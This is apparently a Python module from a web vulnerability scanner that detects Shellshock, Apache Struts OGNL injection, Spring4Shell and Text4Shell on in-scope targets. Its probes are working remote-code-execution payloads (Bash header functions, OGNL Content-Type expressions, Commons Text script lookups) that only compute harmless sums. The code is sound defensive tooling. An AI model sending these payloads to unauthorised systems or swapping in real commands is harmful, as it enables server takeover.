"""Famous remote-code bugs of web platforms: Shellshock, Struts OGNL, Spring4Shell and Text4Shell.

Every proof is a sum. The server is asked to multiply two random numbers, and only the right product in the
answer counts. No command, file or address outside the target is touched.
"""

from __future__ import annotations

import base64
import random
import re
from urllib.parse import urlsplit, urlunsplit

from ..http import Response
from ..models import Finding
from .analysis import clean, token
from .base import Check, ScanContext, register
from .injection import RCE_VECTOR
from .insertion import Point, PointCheck, baseline, point_finding, send
from .oob import listener_for
from .scan_utils import collect_targets, in_scope

_CGI = re.compile(r"/cgi-bin/|/cgi/|\.(?:cgi|sh|pl|fcgi)$", re.I)
_CGI_GUESSES = ("/cgi-bin/status", "/cgi-bin/test.cgi", "/cgi-bin/test-cgi", "/cgi-bin/printenv", "/cgi-bin/admin.cgi", "/cgi-bin/index.cgi")
_STRUTS = re.compile(r"\.(?:action|do)$", re.I)
_JAVA_HINT = re.compile(r"JSESSIONID|Whitelabel Error Page|org\.springframework|Apache Tomcat|X-Application-Context", re.I)


def _factors() -> tuple[int, int]:
    return random.randint(10_000, 40_000), random.randint(10_000, 40_000)


def _shows(text: str, number: int) -> bool:
    return re.search(rf"(?<!\d){number}(?!\d)", text) is not None


def _pages(ctx: ScanContext) -> list[str]:
    """Addresses of the site without their query, in the order they were found."""
    urls = [ctx.base_url, *(r.url for r in ctx.discovery.responses), *(ep.url for ep in collect_targets(ctx))]
    return list(dict.fromkeys(u.split("#")[0].split("?")[0] for u in urls if in_scope(ctx, u)))


def _rce(title: str, bug_class: str, resp: Response, where: str, text: str, fix: str, cwe: str, cve: str, evidence: list) -> Finding:
    return Finding(
        title=title, bug_class=bug_class, severity="critical", url=resp.url, method=resp.method, parameter=where, confidence="confirmed", description=text,
        impact="An attacker can run commands on the server without logging in.", remediation=fix, cwe=cwe, cvss_vector=RCE_VECTOR, evidence=evidence, tags=["rce", cve.lower()],
    )


@register
class ShellshockCheck(Check):
    name = "shellshock"
    bug_class = "injection.shellshock"
    risk = "active"
    description = "Shellshock (CVE-2014-6271 and CVE-2014-6278): CGI programs that let Bash run the text of a request header, proven by a sum"

    def run(self, ctx: ScanContext) -> list[Finding]:
        pages = _pages(ctx)
        targets = [u for u in pages if _CGI.search(urlsplit(u).path)]
        if not ctx.quick:
            origin = ctx.client.origin(ctx.base_url)
            guesses = [origin + g for g in _CGI_GUESSES if in_scope(ctx, origin + g)]
            targets += [u for u in guesses if u not in targets and ctx.client.get(u).status not in (0, 404)]
        if ctx.deep:
            targets += [u for u in pages[:10] if u not in targets]
        return [f for f in ctx.map(lambda u: self._probe(ctx, u), targets) if f]

    @staticmethod
    def _probe(ctx: ScanContext, url: str) -> Finding | None:
        for cve, opening, closing in (("CVE-2014-6271", "() { :;};", ""), ("CVE-2014-6278", "() { _; } >_[$($())] {", " }")):
            a, b = _factors()
            value = f"{opening} echo; echo ombh$(({a}*{b}));{closing}"
            for header in ("User-Agent", "Referer", "Cookie"):
                resp = ctx.client.get(url, headers={header: value})
                if f"ombh{a * b}" in resp.body:
                    return _rce(
                        f"Shellshock ({cve}): Bash runs text from the {header} header", "injection.shellshock", resp, header,
                        f"The header asked Bash to calculate {a} * {b}, and the page answered with {a * b}.",
                        "Update Bash. Replace CGI scripts, or start them through a shell that does not import functions from the environment.", "CWE-78", cve, [resp.evidence(f"{header}: {value}")],
                    )
        return None


@register
class StrutsCheck(Check):
    name = "struts_ognl"
    bug_class = "injection.struts_ognl"
    risk = "active"
    description = "Apache Struts code injection (CVE-2017-5638, the Equifax breach, and CVE-2018-11776): the Content-Type header or the address is run as OGNL, proven by a sum"

    def run(self, ctx: ScanContext) -> list[Finding]:
        pages = [u for u in _pages(ctx) if _STRUTS.search(urlsplit(u).path)]
        seen_struts = any("struts" in r.body.lower() for r in ctx.discovery.responses)
        if ctx.deep or seen_struts:
            pages += [u for u in _pages(ctx)[:10] if u not in pages]
        return [f for f in ctx.map(lambda u: self._header(ctx, u) or self._namespace(ctx, u), pages[:25]) if f]

    @staticmethod
    def _header(ctx: ScanContext, url: str) -> Finding | None:
        a, b = _factors()
        name = "X-" + token("Ombh")
        value = f"%{{#context['com.opensymphony.xwork2.dispatcher.HttpServletResponse'].addHeader('{name}',{a}*{b})}}.multipart/form-data"
        resp = ctx.client.get(url, headers={"Content-Type": value})
        if resp.header(name.lower()).strip() != str(a * b):
            return None
        return _rce(
            "Apache Struts code injection through the Content-Type header (CVE-2017-5638)", "injection.struts_ognl", resp, "Content-Type",
            f"The header was run as an OGNL expression: the server added the header {name} with {a} * {b} = {a * b}.",
            "Update Struts to a supported release (2.5.10.1 / 2.3.32 fixed this one) and check the server for signs of earlier attacks.", "CWE-917", "CVE-2017-5638", [resp.evidence(f"Content-Type: {value}")],
        )

    @staticmethod
    def _namespace(ctx: ScanContext, url: str) -> Finding | None:
        split = urlsplit(url)
        folder, _, leaf = split.path.rpartition("/")
        a, b = _factors()
        probe = urlunsplit((split.scheme, split.netloc, f"{folder}/%24%7B{a}*{b}%7D/{leaf}", "", ""))
        resp = ctx.client.get(probe)
        if resp.status not in (301, 302, 303, 307, 308) or not _shows(resp.header("location"), a * b):
            return None
        return _rce(
            "Apache Struts code injection through the address (CVE-2018-11776)", "injection.struts_ognl", resp, "path",
            f"An expression in the folder part of the address was calculated: the redirect contains {a} * {b} = {a * b}.",
            "Update Struts to 2.5.17 / 2.3.35 or newer and set a namespace for every action.", "CWE-917", "CVE-2018-11776", [resp.evidence(f"path contains ${{{a}*{b}}}")],
        )


@register
class Spring4ShellCheck(Check):
    name = "spring4shell"
    bug_class = "injection.spring4shell"
    risk = "active"
    description = "Spring4Shell (CVE-2022-22965): request parameters can reach the Java class loader, seen from a type error that a made-up name does not cause. Changes nothing"

    def run(self, ctx: ScanContext) -> list[Finding]:
        java = ctx.deep or any(_JAVA_HINT.search(r.body[:20_000] + str(r.headers)) for r in ctx.discovery.responses) or any("java" in t or "tomcat" in t or "spring" in t for t in ctx.discovery.technologies)
        if not java:
            return []
        return [f for f in ctx.map(lambda u: self._probe(ctx, u), _pages(ctx)[:25]) if f]

    def _probe(self, ctx: ScanContext, url: str) -> Finding | None:
        def ask(name: str) -> Response:
            return ctx.client.get(f"{url}?{name}=0")

        # An index cannot be written into the list of addresses, so a reachable class loader answers "bad request".
        hit = ask("class.module.classLoader.URLs%5B0%5D")
        if hit.status != 400:
            return None
        controls = [ask("class.module.classLoader" + token("x") + ".URLs%5B0%5D"), ask(token("p") + "%5B0%5D")]
        if any(c.status == 0 or c.status >= 400 for c in controls) or ask("class.module.classLoader.URLs%5B0%5D").status != 400:
            return None
        return Finding(
            title="Spring4Shell (CVE-2022-22965): the class loader can be reached through request parameters", bug_class=self.bug_class, severity="critical", url=url, parameter="class.module.classLoader",
            confidence="likely", description="A parameter that points at the Java class loader causes a type error (400), while made-up names are ignored. That only happens when Spring binds request parameters to it.",
            impact="On Tomcat with a WAR deployment and Java 9 or newer, an attacker can write a program file and run it.", remediation="Update Spring Framework to 5.3.18 / 5.2.20 or newer (Spring Boot 2.6.6 / 2.5.12).",
            cwe="CWE-94", cvss_vector=RCE_VECTOR, evidence=[hit.evidence("class loader parameter: 400"), controls[0].evidence("made-up parameter: accepted")], tags=["spring4shell", "rce", "cve-2022-22965"],
        )


@register
class Text4ShellCheck(PointCheck):
    name = "text4shell"
    bug_class = "injection.text4shell"
    risk = "active"
    description = "Text4Shell (CVE-2022-42889): Apache Commons Text runs ${script:...} or looks up names, proven by a sum, by localhost, or by your own callback listener"

    def wants(self, ctx: ScanContext, point: Point) -> bool:
        return point.kind != "name" and (ctx.deep or not ctx.quick and point.kind in ("query", "form", "json"))

    def probe(self, ctx: ScanContext, point: Point) -> Finding | None:
        base = baseline(ctx, point)
        if base.status == 0:
            return None
        # The harmless encoder lookup shows whether expressions are handled at all, and saves requests when they are not.
        marker = token("tx")
        first = send(ctx, point, f"${{base64Encoder:{marker}}}")
        a, b = _factors()
        script = f"${{script:javascript:{a}*{b}}}"
        resp = send(ctx, point, script)
        if _shows(clean(resp.body, script), a * b):
            return self._finding(point, f"The expression {script} came back as {a * b}.", [resp.evidence(f"payload: {script}")])
        listener = listener_for(ctx)
        if listener:
            ticket = listener.ticket(point.label)
            payload = f"${{url:UTF-8:{ticket.url}}}"
            asked = send(ctx, point, payload)
            hits = listener.wait(ticket, 0.3)
            if hits and "java" in hits[0].lower():
                return self._finding(point, f"The server opened an address from the expression: {hits[0]}", [asked.evidence(f"payload: {payload}"), {"notes": hits[0]}])
        encoded = base64.b64encode(marker.encode()).decode()
        if encoded not in first.body:
            return None
        lookup = "${dns:address|localhost}"
        named = send(ctx, point, lookup)
        if re.search(r"(?<![\d.])127\.0\.0\.1(?![\d.])", clean(named.body, lookup)) and "127.0.0.1" not in base.body:
            return self._finding(point, "The expression ${dns:address|localhost} was replaced by 127.0.0.1. Fixed versions have this lookup turned off.", [named.evidence(f"payload: {lookup}")])
        return None

    def _finding(self, point: Point, proof: str, evidence: list) -> Finding:
        return point_finding(
            point, title="Text4Shell (CVE-2022-42889)", bug_class=self.bug_class, severity="critical", confidence="confirmed", description=proof + " Apache Commons Text runs expressions from the request.",
            impact="An attacker can run code on the server.", remediation="Update Apache Commons Text to 1.10.0 or newer.", cwe="CWE-94", cvss_vector=RCE_VECTOR, evidence=evidence, tags=["text4shell", "rce", "cve-2022-42889"],
        )
